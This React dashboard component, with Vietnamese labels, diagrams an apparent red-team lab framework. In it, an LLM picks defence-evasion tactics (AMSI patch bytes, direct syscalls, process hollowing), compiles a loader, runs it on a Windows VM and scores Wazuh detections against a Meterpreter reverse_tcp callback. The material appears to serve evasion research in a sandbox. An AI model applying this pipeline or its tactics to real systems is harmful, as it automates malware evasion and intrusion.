import { useState } from 'react';
import clsx from 'clsx';
import {
  Layers,
  ChevronRight,
  CheckCircle2,
  Activity,
  Copy,
  Check,
  Code2,
  FileJson,
  Radio,
  Cpu,
  Terminal,
} from 'lucide-react';
import { useCampaignStore } from '../../store/campaignStore';

interface LayerNode {
  id: string;
  name: string;
  subtitle: string;
  badge: string;
  color: {
    bg: string;
    border: string;
    text: string;
    badgeBg: string;
    badgeText: string;
  };
  liveMetricKey: string;
  components: {
    name: string;
    tech: string;
    desc: string;
    inOut: string;
    contractKey?: string;
  }[];
}

interface ContractPayload {
  title: string;
  protocol: string;
  direction: string;
  description: string;
  payload: any;
}

const CONTRACT_DEFINITIONS: Record<string, ContractPayload> = {
  'ws-live': {
    title: 'WebSocket Broadcast (/ws/live)',
    protocol: 'WebSocket JSON Stream • Port 8000',
    direction: 'Orchestrator ➔ Dashboard Client',
    description: 'Bản tin phát sóng định kỳ (broadcast) gửi trạng thái pipeline, điểm số radar và sự kiện bảo mật.',
    payload: {
      type: 'TELEMETRY_BROADCAST',
      session_id: 'sess-live-r1-20261120',
      iteration: 3,
      current_step: 7,
      step_name: 'EVALUATE_STEALTH',
      scorecard: {
        total_score: 84.5,
        static_score: 92.0,
        behavioral_score: 80.0,
        c2_score: 82.5,
        classification_status: 'Callback_Established',
      },
      active_slot_config: {
        slot_1: 'SLOT_1_02_XOR_DYNAMIC',
        slot_2: 'SLOT_2_01_AMSI_PATCH',
        slot_3: 'SLOT_3_02_DIRECT_SYSCALL',
        slot_4: 'SLOT_4_02_PROCESS_HOLLOWING',
      },
      latest_alert_hits: 1,
      target_threshold: 80.0,
      timestamp: '2026-11-20T12:00:00.000Z',
    },
  },
  'ai-reasoning': {
    title: 'DeepSeek-R1 CoT Completion Payload',
    protocol: 'HTTP POST /v1/chat/completions • Port 11434',
    direction: 'Orchestrator ➔ Ollama / vLLM',
    description: 'Hợp đồng truy vấn suy luận CoT: gửi lỗi telemetry vòng trước để nhận phân tích root cause và lựa chọn tactic.',
    payload: {
      model: 'deepseek-r1:32b-qwen-q8_0',
      temperature: 0.6,
      messages: [
        {
          role: 'system',
          content: 'You are an autonomous evasion strategist. Analyze telemetry events and propose 4-slot tactic mutation.',
        },
        {
          role: 'user',
          content: 'Vòng 2 thất bại do Sysmon Event 10 (Process Access to lsass.exe) bị Wazuh Rule 100085 phát hiện. Hãy đề xuất tactic thay thế.',
        },
      ],
      response_schema: {
        thought: '<think>Phân tích: Event 10 kích hoạt do OpenProcess với quyền PROCESS_ALL_ACCESS. Cần chuyển từ Win32 API sang Direct Syscall với syscall stub độc lập.</think>',
        mutated_slot: 'slot_3',
        selected_tactic: 'SLOT_3_02_DIRECT_SYSCALL',
        ucb_confidence: 0.884,
      },
    },
  },
  'build-jinja': {
    title: 'Jinja2 Modular Assembly Schema',
    protocol: 'Internal IPC / Templating Engine',
    direction: 'Decision Brain ➔ C++ Compiler Generator',
    description: 'Bộ tham số kỹ thuật được truyền vào template C++ để sinh file nguồn loader.cpp trước khi gọi MSVC.',
    payload: {
      template: 'loader.cpp.j2',
      slots: {
        slot_1: { id: 'SLOT_1_02', method: 'DynamicXorEntropyReduction', key_bytes: [0x4f, 0x9a, 0x12] },
        slot_2: { id: 'SLOT_2_01', method: 'AmsiScanBufferPatch', patch_bytes: [0xb8, 0x57, 0x00, 0x07, 0x80, 0xc3] },
        slot_3: { id: 'SLOT_3_02', method: 'DirectSyscallWhispers', stubs: ['NtAllocateVirtualMemory', 'NtWriteVirtualMemory'] },
        slot_4: { id: 'SLOT_4_02', method: 'ProcessHollowing', target_process: 'C:\\Windows\\System32\\RuntimeBroker.exe' },
      },
      compiler_flags: ['/O2', '/MT', '/EHsc', '/W0'],
      output_binary: 'payload.exe',
    },
  },
  'ssh-staging': {
    title: 'Paramiko SSH Execution & Staging',
    protocol: 'SSH / SCP • Port 2222 Reverse Tunnel',
    direction: 'RunPod Engine ➔ Windows 11 VM',
    description: 'Chuyển giao file thực thi đã biên dịch sang thư mục làm việc của Agent và kích hoạt không đồng bộ.',
    payload: {
      remote_host: '192.168.122.150',
      port: 2222,
      auth_method: 'RSA Private Key (2048-bit)',
      destination_path: 'C:\\AgentWorkspace\\src\\payload.exe',
      execution_command: 'cmd.exe /c start "" "C:\\AgentWorkspace\\src\\payload.exe"',
      timeout_seconds: 30,
    },
  },
  'wazuh-alerts': {
    title: 'Wazuh OpenSearch Alert Hit Record',
    protocol: 'REST GET :9200 /wazuh-alerts-*',
    direction: 'Wazuh Indexer ➔ Scoring Engine',
    description: 'Cấu trúc nhật ký sự kiện Sysmon được Wazuh chuẩn hóa để tính điểm thành phần hành vi.',
    payload: {
      timestamp: '2026-11-20T12:05:42.112Z',
      rule: {
        id: '100085',
        level: 10,
        description: 'Sysmon Event 10: Cross-process handle access to RuntimeBroker.exe detected',
        mitre: { id: ['T1055'], tactic: ['Defense Evasion'] },
      },
      data: {
        win: {
          system: { eventID: '10', computer: 'WIN11-TARGET-VM' },
          eventdata: {
            sourceImage: 'C:\\AgentWorkspace\\src\\payload.exe',
            targetImage: 'C:\\Windows\\System32\\RuntimeBroker.exe',
            grantedAccess: '0x1F0FFF',
            callTrace: 'C:\\Windows\\SYSTEM32\\ntdll.dll+9d4f4',
          },
        },
      },
      penalty_applied: -27.0,
    },
  },
  'c2-msf': {
    title: 'Metasploit RPC Session Verification',
    protocol: 'MSF JSON-RPC • Port 55553',
    direction: 'msfrpcd ➔ Scoring Engine',
    description: 'Kiểm tra trạng thái session Meterpreter thành công và đo lường độ ổn định socket kết nối.',
    payload: {
      method: 'session.list',
      active_sessions: {
        '1': {
          type: 'meterpreter',
          tunnel_peer: '192.168.122.150:49214',
          tunnel_local: '0.0.0.0:4444',
          via_payload: 'windows/x64/meterpreter/reverse_tcp',
          platform: 'x64/windows',
          info: 'WIN11-TARGET-VM\\StudentUser',
          latency_ms: 18,
          status: 'ESTABLISHED',
        },
      },
      c2_stability_score: 95.0,
    },
  },
};

const LOGICAL_DATA: LayerNode[] = [
  {
    id: 'layer-1',
    name: 'Layer 1: Orchestration & Multi-Factor Scoring',
    subtitle: 'Giao diện Giám sát, Điều phối Phiên chạy & Chấm điểm 3 Thành phần',
    badge: 'Control Plane',
    color: {
      bg: 'bg-blue-50/70 dark:bg-blue-950/30',
      border: 'border-blue-300 dark:border-blue-800',
      text: 'text-blue-950 dark:text-blue-100',
      badgeBg: 'bg-blue-100 dark:bg-blue-900/70',
      badgeText: 'text-blue-800 dark:text-blue-200',
    },
    liveMetricKey: 'layer-1',
    components: [
      {
        name: 'Vite React Dashboard',
        tech: 'React 19 + Zustand + Tailwind',
        desc: 'Giao diện giám sát vận hành thời gian thực, hiển thị scorecard & timeline.',
        inOut: 'In: WebSocket streams | Out: User commands (Start/Abort)',
        contractKey: 'ws-live',
      },
      {
        name: 'FastAPI Orchestrator Daemon',
        tech: 'Python 3.10 + Uvicorn + Asyncio',
        desc: 'Điều phối luồng công việc, quản lý state_store và phát sóng WebSocket broadcast.',
        inOut: 'In: REST API triggers | Out: JSON live telemetry events',
        contractKey: 'ws-live',
      },
      {
        name: 'Multi-Factor Scoring Engine',
        tech: 'Weighted Evasion Matrix (25/50/25)',
        desc: 'Thuật toán chấm điểm: Static (25%) + Behavioral Stealth (50%) + C2 Callback (25%).',
        inOut: 'In: Defender & Wazuh alerts | Out: ScoreCard (0-100 pts)',
        contractKey: 'wazuh-alerts',
      },
    ],
  },
  {
    id: 'layer-2',
    name: 'Layer 2: AI Brain & Decision Intelligence',
    subtitle: 'Mô hình Suy luận Chain-of-Thought DeepSeek-R1 & Bandit Tối ưu',
    badge: 'AI Core',
    color: {
      bg: 'bg-indigo-50/70 dark:bg-indigo-950/30',
      border: 'border-indigo-300 dark:border-indigo-800',
      text: 'text-indigo-950 dark:text-indigo-100',
      badgeBg: 'bg-indigo-100 dark:bg-indigo-900/70',
      badgeText: 'text-indigo-800 dark:text-indigo-200',
    },
    liveMetricKey: 'layer-2',
    components: [
      {
        name: 'DeepSeek-R1 Distill Qwen-32B',
        tech: 'Ollama GGUF Q8_0 / vLLM API',
        desc: 'Mô hình ngôn ngữ phân tích nguyên nhân gốc từ nhật ký cảnh báo và đề xuất điều chỉnh cấu hình.',
        inOut: 'In: Telemetry digests | Out: Chain-of-thought (<think>) & Tactic ranking',
        contractKey: 'ai-reasoning',
      },
      {
        name: 'UCB1 Multi-Armed Bandit Selector',
        tech: 'Upper Confidence Bound Algorithm',
        desc: 'Cân bằng giữa khai thác chiến thuật có win rate cao và thăm dò chiến thuật mới.',
        inOut: 'In: Historical scores & trials | Out: Optimal 4-slot tactic bundle',
        contractKey: 'build-jinja',
      },
    ],
  },
  {
    id: 'layer-3',
    name: 'Layer 3: Weaponization & Cross-Compilation',
    subtitle: 'Sinh mã Tự động Jinja2 & Trình biên dịch C++ PE64 MSVC',
    badge: 'Build Pipeline',
    color: {
      bg: 'bg-emerald-50/70 dark:bg-emerald-950/30',
      border: 'border-emerald-300 dark:border-emerald-800',
      text: 'text-emerald-950 dark:text-emerald-100',
      badgeBg: 'bg-emerald-100 dark:bg-emerald-900/70',
      badgeText: 'text-emerald-800 dark:text-emerald-200',
    },
    liveMetricKey: 'layer-3',
    components: [
      {
        name: 'Jinja2 Modular Template Engine',
        tech: '4-Slot Template Architecture',
        desc: 'Lắp ráp mã C++: Slot 1 (XOR/Entropy), Slot 2 (ETW/AMSI), Slot 3 (Syscall), Slot 4 (Injection).',
        inOut: 'In: Tactic selection config | Out: Pure C++ source file (.cpp)',
        contractKey: 'build-jinja',
      },
      {
        name: 'Microsoft Visual C++ (MSVC cl.exe)',
        tech: 'MSVC cl.exe /O2 /MT /EHsc /W0 & rc.exe',
        desc: 'Biên dịch C++ PE64 tĩnh (/MT), tối ưu hóa (/O2), nhúng tài nguyên rc.exe và liên kết SysWhispers2 obj.',
        inOut: 'In: loader.cpp + resource.rc | Out: payload.exe binary',
        contractKey: 'ssh-staging',
      },
    ],
  },
  {
    id: 'layer-4',
    name: 'Layer 4: Target Endpoint Execution & Sandbox',
    subtitle: 'Máy ảo Thao trường Windows 11 & Cơ chế Xâm nhập Bộ nhớ',
    badge: 'Victim Sandbox',
    color: {
      bg: 'bg-amber-50/70 dark:bg-amber-950/25',
      border: 'border-amber-300 dark:border-amber-800',
      text: 'text-amber-950 dark:text-amber-100',
      badgeBg: 'bg-amber-100 dark:bg-amber-900/70',
      badgeText: 'text-amber-800 dark:text-amber-200',
    },
    liveMetricKey: 'layer-4',
    components: [
      {
        name: 'Paramiko SSH Staging Client',
        tech: 'Encrypted Remote File Transfer',
        desc: 'Tự động đưa binary .exe vào C:\\AgentWorkspace\\src thông qua reverse tunnel SSH.',
        inOut: 'In: payload.exe từ RunPod | Out: Thực thi tiến trình ngầm trong VM',
        contractKey: 'ssh-staging',
      },
      {
        name: 'In-Memory Injection Engine',
        tech: 'Process Hollowing / APC / Syscall',
        desc: 'Khai thác kỹ thuật vượt rào: Unhooking .text ntdll, dập tắt AMSI và khởi tạo shellcode.',
        inOut: 'In: Shellcode buffer | Out: Reverse TCP callback về C2 Handler',
        contractKey: 'c2-msf',
      },
    ],
  },
  {
    id: 'layer-5',
    name: 'Layer 5: SIEM Detection & Telemetry Analytics',
    subtitle: 'Thu thập Sự kiện Sysmon v15, Luật Wazuh EDR & Kiểm chứng Meterpreter',
    badge: 'EDR Telemetry',
    color: {
      bg: 'bg-purple-50/70 dark:bg-purple-950/30',
      border: 'border-purple-300 dark:border-purple-800',
      text: 'text-purple-950 dark:text-purple-100',
      badgeBg: 'bg-purple-100 dark:bg-purple-900/70',
      badgeText: 'text-purple-800 dark:text-purple-200',
    },
    liveMetricKey: 'layer-5',
    components: [
      {
        name: 'Wazuh Indexer & Rule Engine',
        tech: 'Wazuh v4.8 + OpenSearch API',
        desc: 'Đối sánh sự kiện Sysmon với 15+ luật EDR (Event ID 1, 8, 10, 25; rule level 0-16).',
        inOut: 'In: Syslog từ Windows 11 | Out: Alert hits JSON qua REST port 9200',
        contractKey: 'wazuh-alerts',
      },
      {
        name: 'Metasploit RPC Session Manager',
        tech: 'msfrpcd + pymetasploit3',
        desc: 'Giám sát session Meterpreter: đo lường độ trễ (latency), uptime kết nối và kiểm tra socket.',
        inOut: 'In: Reverse TCP 4444 | Out: Session stability metrics gửi về Scoring',
        contractKey: 'c2-msf',
      },
    ],
  },
];

export function VisualLogicalDiagram() {
  const [selectedLayer, setSelectedLayer] = useState<string>('layer-1');
  const [hoveredLayer, setHoveredLayer] = useState<string | null>(null);
  const [inspectorTab, setInspectorTab] = useState<'components' | 'contract'>('contract');
  const [activeContractKey, setActiveContractKey] = useState<string>('ws-live');
  const [copiedContract, setCopiedContract] = useState<boolean>(false);

  const campaign = useCampaignStore((s) => s.campaign);
  const systemHealth = useCampaignStore((s) => s.systemHealth);
  const securityEvents = useCampaignStore((s) => s.securityEvents);
  const reasoningEntries = useCampaignStore((s) => s.reasoningEntries);
  const currentScorecard = useCampaignStore((s) => s.currentScorecard);
  const envInfo = useCampaignStore((s) => s.envInfo);

  const activeHighlightId = hoveredLayer || selectedLayer;
  const current = LOGICAL_DATA.find((l) => l.id === selectedLayer) || LOGICAL_DATA[0];
  const currentContract = CONTRACT_DEFINITIONS[activeContractKey] || CONTRACT_DEFINITIONS['ws-live'];

  const handleCopyContract = () => {
    navigator.clipboard.writeText(JSON.stringify(currentContract.payload, null, 2));
    setCopiedContract(true);
    setTimeout(() => setCopiedContract(false), 2000);
  };

  const renderLiveLayerMetric = (layerId: string) => {
    switch (layerId) {
      case 'layer-1':
        return (
          <div className="flex items-center gap-1.5 text-[11px] font-mono text-zinc-700 dark:text-zinc-300">
            <span className="w-1.5 h-1.5 rounded-full bg-emerald-600 dark:bg-emerald-400 animate-pulse" aria-hidden="true" />
            <span>WS: {campaign.is_running ? 'STREAMING' : 'READY'}</span>
            <span className="text-zinc-400 dark:text-zinc-600">|</span>
            <span>{systemHealth?.duration_ms ? `${Math.round(systemHealth.duration_ms)}ms` : '24ms'}</span>
          </div>
        );
      case 'layer-2':
        return (
          <div className="flex items-center gap-1.5 text-[11px] font-mono text-zinc-700 dark:text-zinc-300">
            <Cpu size={12} className="text-indigo-700 dark:text-indigo-400" aria-hidden="true" />
            <span>DeepSeek-R1-32B</span>
            <span className="text-zinc-400 dark:text-zinc-600">|</span>
            <span className="text-indigo-700 dark:text-indigo-300 font-bold">{reasoningEntries.length} CoT trace</span>
          </div>
        );
      case 'layer-3':
        return (
          <div className="flex items-center gap-1.5 text-[11px] font-mono text-zinc-700 dark:text-zinc-300">
            <Code2 size={12} className="text-emerald-700 dark:text-emerald-400" aria-hidden="true" />
            <span>MSVC cl.exe x64</span>
            <span className="text-zinc-400 dark:text-zinc-600">|</span>
            <span>/MT Static</span>
          </div>
        );
      case 'layer-4':
        return (
          <div className="flex items-center gap-1.5 text-[11px] font-mono text-zinc-700 dark:text-zinc-300">
            <Terminal size={12} className="text-amber-700 dark:text-amber-400" aria-hidden="true" />
            <span>{envInfo.target_ip || '192.168.122.150'}</span>
            <span className="text-zinc-400 dark:text-zinc-600">|</span>
            <span>SSH:2222</span>
          </div>
        );
      case 'layer-5':
        return (
          <div className="flex items-center gap-1.5 text-[11px] font-mono text-zinc-700 dark:text-zinc-300">
            <Radio size={12} className="text-purple-700 dark:text-purple-400" aria-hidden="true" />
            <span>Sysmon+Wazuh</span>
            <span className="text-zinc-400 dark:text-zinc-600">|</span>
            <span className="text-rose-700 dark:text-rose-400 font-bold">{securityEvents.length} logs</span>
          </div>
        );
      default:
        return null;
    }
  };

  return (
    <div className="space-y-6">
      {/* Overview Banner */}
      <div className="bg-white dark:bg-[#111114] border border-zinc-200 dark:border-zinc-800 rounded-lg p-4 flex flex-col sm:flex-row sm:items-center justify-between gap-3">
        <div>
          <h3 className="text-xs font-bold uppercase tracking-wider text-zinc-950 dark:text-zinc-50 flex items-center gap-2">
            <Layers size={14} className="text-blue-700 dark:text-blue-400" aria-hidden="true" />
            <span>Sơ đồ 5 Tầng Kiến trúc Phần mềm (AI-WATF Service Blueprint)</span>
          </h3>
          <p className="text-xs text-zinc-600 dark:text-zinc-400 mt-0.5">
            Mô hình phân tầng khép kín: Control Plane ➔ AI Brain ➔ Weaponization ➔ Target Endpoint ➔ SIEM Telemetry
          </p>
        </div>

        <div className="flex items-center gap-2 text-xs font-mono bg-zinc-50 dark:bg-zinc-900 px-3 py-1.5 rounded-md text-zinc-700 dark:text-zinc-300 border border-zinc-200 dark:border-zinc-800 shrink-0">
          <Activity size={13} className="text-emerald-600 dark:text-emerald-400 animate-pulse" aria-hidden="true" />
          <span>Trạng thái:</span>
          <span className="font-semibold text-emerald-700 dark:text-emerald-400">
            {campaign.is_running ? 'ĐANG CHẠY CHIẾN DỊCH' : 'SẴN SÀNG ĐIỀU PHỐI'}
          </span>
          {currentScorecard && (
            <>
              <span className="text-zinc-400 dark:text-zinc-600">|</span>
              <span>
                Điểm: <strong className="text-blue-700 dark:text-blue-400">{currentScorecard.total_weighted_score.toFixed(1)}đ</strong>
              </span>
            </>
          )}
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6 items-start">
        {/* Left: 5 Interactive Layer Bars */}
        <div className="lg:col-span-7 space-y-3">
          {LOGICAL_DATA.map((layer, idx) => {
            const isSelected = selectedLayer === layer.id;
            return (
              <div key={layer.id} className="relative">
                {idx > 0 && (
                  <div className="flex items-center justify-center my-1 relative z-10">
                    <button
                      type="button"
                      onClick={() => {
                        const contractMap: Record<number, string> = {
                          1: 'ai-reasoning',
                          2: 'build-jinja',
                          3: 'ssh-staging',
                          4: 'wazuh-alerts',
                        };
                        setActiveContractKey(contractMap[idx] || 'ws-live');
                        setInspectorTab('contract');
                      }}
                      className="px-2.5 py-0.5 rounded-full bg-white dark:bg-zinc-900 hover:bg-blue-50 dark:hover:bg-blue-950/60 border border-zinc-300 dark:border-zinc-700 hover:border-blue-400 text-[11px] font-mono text-zinc-700 dark:text-zinc-300 hover:text-blue-700 dark:hover:text-blue-300 transition-colors cursor-pointer flex items-center gap-1 shadow-2xs"
                      title="Bấm để kiểm tra hợp đồng dữ liệu giữa 2 tầng"
                    >
                      <span className="w-1.5 h-1.5 rounded-full bg-blue-600 dark:bg-blue-400" aria-hidden="true" />
                      <span>
                        {idx === 1 && 'POST /v1/chat/completions (CoT prompt & tactic)'}
                        {idx === 2 && 'Jinja2 IPC Context (4-slot JSON)'}
                        {idx === 3 && 'SSH SCP :2222 (payload.exe staging)'}
                        {idx === 4 && 'Sysmon EventLog + TCP :4444 Meterpreter'}
                      </span>
                      <ChevronRight size={11} className="text-zinc-600 dark:text-zinc-400" aria-hidden="true" />
                    </button>
                  </div>
                )}

                <div
                  onClick={() => {
                    setSelectedLayer(layer.id);
                    if (layer.components[0]?.contractKey) {
                      setActiveContractKey(layer.components[0].contractKey);
                    }
                  }}
                  onMouseEnter={() => setHoveredLayer(layer.id)}
                  onMouseLeave={() => setHoveredLayer(null)}
                  className={clsx(
                    'p-3.5 rounded-xl border transition-all cursor-pointer relative overflow-hidden duration-150',
                    layer.color.bg,
                    isSelected
                      ? `${layer.color.border} ring-2 ring-blue-500/30 shadow-xs opacity-100`
                      : activeHighlightId
                      ? 'border-zinc-200 dark:border-zinc-800 opacity-65 hover:opacity-100'
                      : 'border-zinc-200 dark:border-zinc-800 hover:border-zinc-300 opacity-100'
                  )}
                >
                  <div className="flex flex-wrap items-center justify-between gap-2">
                    <div className="flex items-center gap-2.5">
                      <div
                        className={clsx(
                          'w-6 h-6 rounded-lg flex items-center justify-center text-xs font-bold border shrink-0',
                          layer.color.badgeBg,
                          layer.color.badgeText,
                          layer.color.border
                        )}
                      >
                        {idx + 1}
                      </div>
                      <div>
                        <h4 className={clsx('text-xs font-bold', layer.color.text)}>{layer.name}</h4>
                        <p className="text-xs text-zinc-600 dark:text-zinc-400 mt-0.5">{layer.subtitle}</p>
                      </div>
                    </div>

                    <div className="flex items-center gap-2">
                      {renderLiveLayerMetric(layer.id)}
                      <ChevronRight
                        size={14}
                        aria-hidden="true"
                        className={clsx(
                          'transition-transform',
                          isSelected ? 'text-blue-700 dark:text-blue-400 translate-x-0.5' : 'text-zinc-600 dark:text-zinc-400'
                        )}
                      />
                    </div>
                  </div>

                  <div className="flex flex-wrap items-center gap-1.5 mt-2.5 pt-2 border-t border-zinc-200/70 dark:border-zinc-800/80">
                    <span className="text-[11px] text-zinc-600 dark:text-zinc-400 font-mono mr-1">Modules:</span>
                    {layer.components.map((c) => (
                      <button
                        key={c.name}
                        type="button"
                        onClick={(e) => {
                          e.stopPropagation();
                          setSelectedLayer(layer.id);
                          if (c.contractKey) {
                            setActiveContractKey(c.contractKey);
                            setInspectorTab('contract');
                          }
                        }}
                        className="px-2 py-0.5 bg-white dark:bg-zinc-900 text-zinc-800 dark:text-zinc-200 text-[11px] font-mono rounded border border-zinc-200 dark:border-zinc-700 hover:border-blue-500 hover:text-blue-700 dark:hover:text-blue-300 transition-colors shadow-2xs cursor-pointer"
                      >
                        {c.name}
                      </button>
                    ))}
                  </div>
                </div>
              </div>
            );
          })}
        </div>

        {/* Right: Inspector Drawer */}
        <div className="lg:col-span-5 bg-white dark:bg-[#111114] border border-zinc-200 dark:border-zinc-800 rounded-xl shadow-xs overflow-hidden sticky top-4">
          <div className="p-3 bg-zinc-50 dark:bg-zinc-900 border-b border-zinc-200 dark:border-zinc-800 flex flex-wrap items-center justify-between gap-2">
            <div className="flex items-center gap-1 bg-white dark:bg-zinc-950 p-0.5 rounded-md border border-zinc-200 dark:border-zinc-700">
              <button
                type="button"
                onClick={() => setInspectorTab('contract')}
                aria-pressed={inspectorTab === 'contract'}
                className={clsx(
                  'px-2.5 py-1 rounded text-xs font-medium transition-colors cursor-pointer flex items-center gap-1.5',
                  inspectorTab === 'contract'
                    ? 'bg-zinc-900 dark:bg-blue-600 text-white shadow-2xs'
                    : 'text-zinc-700 dark:text-zinc-300 hover:text-zinc-950 dark:hover:text-white'
                )}
              >
                <FileJson size={12} aria-hidden="true" />
                <span>Hợp đồng (Contract)</span>
              </button>

              <button
                type="button"
                onClick={() => setInspectorTab('components')}
                aria-pressed={inspectorTab === 'components'}
                className={clsx(
                  'px-2.5 py-1 rounded text-xs font-medium transition-colors cursor-pointer flex items-center gap-1.5',
                  inspectorTab === 'components'
                    ? 'bg-zinc-900 dark:bg-blue-600 text-white shadow-2xs'
                    : 'text-zinc-700 dark:text-zinc-300 hover:text-zinc-950 dark:hover:text-white'
                )}
              >
                <Layers size={12} aria-hidden="true" />
                <span>Thành phần Tầng</span>
              </button>
            </div>

            <span className={clsx('px-2 py-0.5 rounded text-[11px] font-bold border font-mono', current.color.badgeBg, current.color.badgeText, current.color.border)}>
              {current.badge}
            </span>
          </div>

          {inspectorTab === 'contract' ? (
            <div className="p-4 space-y-3.5">
              <div>
                <span className="text-[11px] uppercase font-mono tracking-wider text-zinc-600 dark:text-zinc-400 block mb-1.5">
                  Chọn Hợp đồng truyền tải (Protocol Payload):
                </span>
                <div className="flex flex-wrap gap-1.5">
                  {Object.entries(CONTRACT_DEFINITIONS).map(([key, def]) => (
                    <button
                      key={key}
                      type="button"
                      onClick={() => setActiveContractKey(key)}
                      aria-pressed={activeContractKey === key}
                      className={clsx(
                        'px-2 py-1 rounded text-[11px] font-mono transition-colors cursor-pointer border',
                        activeContractKey === key
                          ? 'bg-blue-700 text-white border-blue-700 font-semibold'
                          : 'bg-zinc-50 dark:bg-zinc-900 hover:bg-zinc-100 dark:hover:bg-zinc-800 text-zinc-700 dark:text-zinc-300 border-zinc-200 dark:border-zinc-700'
                      )}
                    >
                      {def.title.split(' ')[0]}
                    </button>
                  ))}
                </div>
              </div>

              <div className="p-3 bg-zinc-50 dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-lg text-xs space-y-2">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <div className="font-semibold text-zinc-950 dark:text-zinc-50 flex items-center gap-1.5">
                    <Code2 size={13} className="text-blue-700 dark:text-blue-400" aria-hidden="true" />
                    <span>{currentContract.title}</span>
                  </div>
                  <button
                    type="button"
                    onClick={handleCopyContract}
                    aria-label="Sao chép JSON hợp đồng"
                    className="flex items-center gap-1 px-2 py-0.5 rounded text-xs font-medium bg-white dark:bg-zinc-800 hover:bg-zinc-100 dark:hover:bg-zinc-700 text-zinc-700 dark:text-zinc-200 border border-zinc-200 dark:border-zinc-700 transition-colors cursor-pointer"
                  >
                    {copiedContract ? <Check size={11} className="text-emerald-600 dark:text-emerald-400" aria-hidden="true" /> : <Copy size={11} aria-hidden="true" />}
                    <span>{copiedContract ? 'Đã sao chép' : 'Sao chép JSON'}</span>
                  </button>
                </div>

                <div className="grid grid-cols-2 gap-2 text-[11px] font-mono pt-1.5 border-t border-zinc-200 dark:border-zinc-800">
                  <div>
                    <span className="text-zinc-600 dark:text-zinc-400 block">Giao thức:</span>
                    <span className="text-zinc-900 dark:text-zinc-100 font-medium">{currentContract.protocol}</span>
                  </div>
                  <div>
                    <span className="text-zinc-600 dark:text-zinc-400 block">Chiều truyền:</span>
                    <span className="text-zinc-900 dark:text-zinc-100 font-medium">{currentContract.direction}</span>
                  </div>
                </div>

                <p className="text-xs text-zinc-700 dark:text-zinc-300 leading-snug">{currentContract.description}</p>
              </div>

              <div className="border border-zinc-200 dark:border-zinc-800 rounded-lg overflow-hidden bg-zinc-950 text-zinc-100 font-mono text-xs">
                <div className="px-3 py-1.5 bg-zinc-900 border-b border-zinc-800 flex items-center justify-between text-[11px] text-zinc-300">
                  <span>payload_schema.json</span>
                  <span>application/json</span>
                </div>
                <div className="p-3 max-h-64 overflow-y-auto leading-relaxed selection:bg-blue-600">
                  <pre className="whitespace-pre-wrap">{JSON.stringify(currentContract.payload, null, 2)}</pre>
                </div>
              </div>
            </div>
          ) : (
            <div className="p-4 space-y-3">
              <div className="text-xs text-zinc-600 dark:text-zinc-400">
                Các thành phần phần mềm trực thuộc <strong className="text-zinc-900 dark:text-zinc-100">{current.name}</strong>:
              </div>

              {current.components.map((comp) => (
                <div
                  key={comp.name}
                  className="p-3 bg-zinc-50/70 dark:bg-zinc-900 rounded-lg border border-zinc-200 dark:border-zinc-800 text-xs space-y-1.5 hover:bg-zinc-50 dark:hover:bg-zinc-800/70 transition-colors"
                >
                  <div className="flex flex-wrap items-center justify-between gap-1.5">
                    <span className="font-bold text-zinc-950 dark:text-zinc-50 text-xs flex items-center gap-1.5">
                      <CheckCircle2 size={13} className="text-emerald-600 dark:text-emerald-400" aria-hidden="true" />
                      {comp.name}
                    </span>
                    <span className="text-[11px] font-mono text-blue-700 dark:text-blue-300 bg-blue-50 dark:bg-blue-950/60 px-1.5 py-0.5 rounded border border-blue-200 dark:border-blue-800">
                      {comp.tech}
                    </span>
                  </div>

                  <p className="text-xs text-zinc-700 dark:text-zinc-300 leading-snug">{comp.desc}</p>

                  <div className="text-[11px] font-mono bg-white dark:bg-zinc-950 p-1.5 rounded border border-zinc-200 dark:border-zinc-800 text-zinc-700 dark:text-zinc-300">
                    <strong className="text-zinc-900 dark:text-zinc-100 font-semibold">I/O:</strong> {comp.inOut}
                  </div>

                  {comp.contractKey && (
                    <button
                      type="button"
                      onClick={() => {
                        setActiveContractKey(comp.contractKey!);
                        setInspectorTab('contract');
                      }}
                      className="text-xs font-mono text-blue-700 dark:text-blue-400 hover:text-blue-900 dark:hover:text-blue-300 flex items-center gap-1 cursor-pointer mt-1"
                    >
                      <FileJson size={12} aria-hidden="true" />
                      <span>Xem hợp đồng payload liên kết</span>
                    </button>
                  )}
                </div>
              ))}
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
